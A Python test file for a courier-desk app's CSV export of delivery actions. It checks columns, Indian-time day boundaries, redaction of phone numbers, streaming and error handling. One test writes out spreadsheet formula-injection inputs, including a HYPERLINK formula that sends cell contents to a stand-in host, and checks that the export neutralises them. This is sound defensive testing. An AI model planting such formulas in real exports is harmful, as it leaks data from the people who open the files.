"""The CSV file with every courier action of a period."""

import csv
import io
from collections.abc import AsyncIterator
from datetime import date, datetime, timedelta
from typing import Any

import pytest

from integration.desk_support import ADDRESS, DESK, PHONE, Team, add_team
from integration.signing_in import Site, open_site
from secondknock.clock import IST
from secondknock.contracts import WriteOp
from secondknock.db.models import Conversation, OutboxWrite
from secondknock.metrics import export
from secondknock.metrics.period import Period

NOON = datetime(2026, 12, 20, 12, 0, tzinfo=IST)
PERIOD = Period(date(2026, 12, 20), date(2026, 12, 20))
DAY = {"from": "2026-12-20", "to": "2026-12-20"}


@pytest.fixture
async def site(database_url: str) -> AsyncIterator[Site]:
    async with open_site(database_url) as site:
        yield site


@pytest.fixture
async def team(site: Site) -> Team:
    return await add_team(site)


async def action(
    team: Team,
    said_at: datetime = NOON,
    op: WriteOp = WriteOp.REATTEMPT,
    payload: dict[str, Any] | None = None,
    *,
    shipment: dict[str, Any] | None = None,
    **values: Any,
) -> tuple[Conversation, OutboxWrite]:
    row = await team.conversation(shipment=shipment, reason="ADDRESS_ISSUE")
    yes = await team.message(row, "customer", "Yes", created_at=said_at)
    return row, await team.write(row, op, payload, yes=yes, **values)


async def download(team: Team, **params: str) -> list[dict[str, str]]:
    answer = await (await team.browser()).get(f"{DESK}/export.csv", params=DAY | params)
    assert answer.status_code == 200
    assert answer.headers["content-type"] == "text/csv; charset=utf-8"
    assert answer.headers["content-disposition"].startswith("attachment;")
    assert answer.headers["cache-control"] == "no-store"
    text = answer.content.decode("utf-8")
    assert text.startswith("\ufeff")  # for Excel
    return list(csv.DictReader(io.StringIO(text.removeprefix("\ufeff"))))


async def test_one_row_for_each_action(team: Team) -> None:
    row, write = await action(
        team,
        op=WriteOp.REATTEMPT,
        payload={"date": "2026-12-22", "slot": "evening"},
        shipment={"awb": "DLVTEST1"},
        attempts=2,
        replayed=True,
        confirmation={"proof": "read"},
        finished_at=NOON + timedelta(minutes=1),
    )
    _, refused = await action(
        team,
        op=WriteOp.ADDRESS,
        payload=ADDRESS,
        shipment={"awb": "DLVTEST2"},
        state="rejected",
        error_code="INVALID_PINCODE",
        finished_at=NOON,
    )
    common = {"brand": "Example Brand", "reason": "ADDRESS_ISSUE", "language": "en"}
    first, second = await download(team)
    assert first == common | {
        "conversation": str(row.ref),
        "awb": "DLVTEST1",
        "simulated": "no",
        "action": "reattempt",
        "delivery_date": "2026-12-22",
        "delivery_slot": "evening",
        "address": "",
        "landmark": "",
        "pincode": "",
        "state": "settled",
        "error": "",
        "tries": "2",
        "idempotency_key": str(write.idempotency_key),
        "answer_replayed": "yes",
        "proof": "read",
        "understood_by": "rule",
        "customer_confirmed_at": "2026-12-20T12:00:00+05:30",
        "courier_confirmed_at": "2026-12-20T12:01:00+05:30",
        "staff_basis": "",
        "staff_decided_at": "",
    }
    assert second["idempotency_key"] == str(refused.idempotency_key)
    parts = ("address", "landmark", "pincode")
    assert [second[name] for name in parts] == list(ADDRESS.values())
    assert (second["state"], second["error"]) == ("rejected", "INVALID_PINCODE")
    # Refused, so the courier confirmed nothing.
    assert second["courier_confirmed_at"] == ""


async def test_the_day_is_the_one_of_the_yes_in_india(team: Team) -> None:
    for minutes, awb in ((-1, "BEFORE"), (0, "FIRST"), (24 * 60 - 1, "LAST"), (24 * 60, "AFTER")):
        said_at = datetime(2026, 12, 20, tzinfo=IST) + timedelta(minutes=minutes)
        await action(team, said_at, shipment={"awb": awb})
    await action(await add_team(team.site), shipment={"awb": "THEIRS"})
    assert [row["awb"] for row in await download(team)] == ["FIRST", "LAST"]


async def test_an_empty_file_still_has_its_columns(team: Team) -> None:
    answer = await (await team.browser()).get(f"{DESK}/export.csv", params=DAY)
    [columns] = csv.reader(io.StringIO(answer.text.removeprefix("\ufeff")))
    assert columns == list(export.COLUMNS)


async def test_what_customers_and_shops_typed_runs_no_formula(team: Team) -> None:
    formula = '=HYPERLINK("https://example.com/?x="&A1,"Click")'
    hostile = {"line1": formula, "landmark": "\t+1", "pincode": "@SUM(1)"}
    await action(team, op=WriteOp.ADDRESS, payload=hostile, shipment={"awb": "-1+1"})
    text = f"a\r\n=1+1\r\n{formula}"
    await action(team, op=WriteOp.ADDRESS, payload=hostile | {"line1": text})
    rows = await download(team)
    # Two rows, so a line break in a cell makes no new one.
    assert len(rows) == 2
    for row in rows:
        for cell in row.values():
            assert not cell.startswith(("=", "+", "-", "@", "\t", "\r", "\n"))
    assert rows[0]["address"] == "'" + formula
    assert rows[0]["awb"] == "'-1+1"


async def test_no_phone_number_and_no_conversation_id(team: Team) -> None:
    rows = []
    for text in (f"Flat 12, call {PHONE}", "Flat 12, ९०००००००१२"):
        row, _ = await action(team, op=WriteOp.ADDRESS, payload=ADDRESS | {"line1": text})
        rows.append(row)
        await action(
            team, op=WriteOp.ADDRESS, payload=ADDRESS | {"landmark": f"https://x.test/{row.id}"}
        )
    answer = await (await team.browser()).get(f"{DESK}/export.csv", params=DAY)
    assert answer.text.count("Flat 12") >= 2
    for secret in (PHONE, "९०००००००१२", *(row.id for row in rows)):
        assert secret not in answer.text


@pytest.mark.parametrize("actions", [0, 3, 4, 5])
async def test_long_files_come_in_parts_without_holding_a_connection(
    team: Team, actions: int, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(export, "ROWS_AT_ONCE", 2)
    keys = [str((await action(team))[1].idempotency_key) for _ in range(actions)]
    parts = []
    async for part in export.export_lines(team.sessions, team.tenant_id, PERIOD):
        # A slow download waits here.
        assert team.site.app.state.engine.pool.checkedout() == 0
        parts.append(part)
    assert len(parts) == actions // 2 + 1
    rows = csv.DictReader(io.StringIO("".join(parts).removeprefix("\ufeff")))
    assert [row["idempotency_key"] for row in rows] == keys


async def test_a_broken_database_is_an_error_and_not_an_empty_file(
    team: Team, monkeypatch: pytest.MonkeyPatch
) -> None:
    async def fail(*args: Any) -> None:
        raise OSError("canary")

    browser = await team.browser()
    monkeypatch.setattr(export, "_read", fail)
    with pytest.raises(OSError, match="canary"):
        await browser.get(f"{DESK}/export.csv")
